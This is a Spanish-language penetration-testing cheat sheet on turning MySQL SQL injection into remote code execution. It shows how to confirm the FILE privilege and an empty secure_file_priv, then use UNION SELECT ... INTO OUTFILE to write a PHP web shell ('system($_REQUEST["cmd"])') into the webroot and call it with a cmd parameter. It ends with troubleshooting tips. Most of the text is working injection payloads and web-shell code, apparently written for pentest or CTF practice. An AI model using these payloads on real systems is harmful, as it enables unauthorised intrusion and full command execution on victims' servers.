---
tags:
  - webapp
  - sqli
  - rce
---
## Conceptos Clave (TL;DR)

* Con privilegio `FILE` y una ruta escribible, MySQL puede **escribir archivos** en el servidor mediante `INTO OUTFILE` / `INTO DUMPFILE`.
* El objetivo típico es escribir una **web shell** en el webroot para obtener ejecución de comandos (RCE).
* Requisitos: privilegio `FILE`, `secure_file_priv` no restrictivo (vacío) y conocer una ruta del webroot con permisos de escritura.
* `INTO OUTFILE` añade formato (saltos de línea) y sirve para texto; `INTO DUMPFILE` escribe binario crudo (útil para ejecutables).

## Herramientas Clave

* **INTO OUTFILE / INTO DUMPFILE**: Escritura de archivos desde SQL.
* **Navegador**: Para invocar la web shell escrita.

## Metodología Paso a Paso

### Fase 1: Confirmar escritura
Verificar privilegio `FILE` y que `secure_file_priv` esté vacío (permite escribir en cualquier ruta).

### Fase 2: Localizar el webroot
Identificar la ruta servida por el servidor web (`/var/www/html`, `C:/xampp/htdocs`) mediante lectura previa de configuración o mensajes de error.

### Fase 3: Escribir la web shell
Usar `UNION SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/var/www/html/shell.php'` y luego invocarla por navegador.

## Cheat Sheet de Comandos

```sql
-- CONFIRMAR secure_file_priv VACÍO
' UNION SELECT 1,variable_value,3 FROM information_schema.global_variables WHERE variable_name='secure_file_priv'-- -

-- ESCRIBIR UN ARCHIVO DE PRUEBA
' UNION SELECT 1,'test',3 INTO OUTFILE '/var/www/html/proof.txt'-- -

-- ESCRIBIR WEB SHELL PHP
' UNION SELECT '',' <?php system($_REQUEST["cmd"]); ?> ','' INTO OUTFILE '/var/www/html/shell.php'-- -

-- INVOCAR LA WEB SHELL (navegador / curl)
-- http://TARGET/shell.php?cmd=id
```

## "Gotchas" y Troubleshooting

* **Número de columnas**: El `INTO OUTFILE` se aplica a todas las columnas del `UNION SELECT`; ajustar las posiciones para que la shell quede limpia (usar '' en las que no interesan).
* **Permisos del SO**: Aunque MySQL tenga `FILE`, el usuario del sistema que corre MySQL debe poder escribir en el webroot; si no, elegir `/tmp` u otra ruta escribible.
* **secure_file_priv**: Si no está vacío, la escritura fallará silenciosamente; es la causa más común de fallo.
* **DUMPFILE vs OUTFILE**: `DUMPFILE` escribe el contenido tal cual (una fila, sin formato) — necesario para subir binarios; `OUTFILE` es para texto.
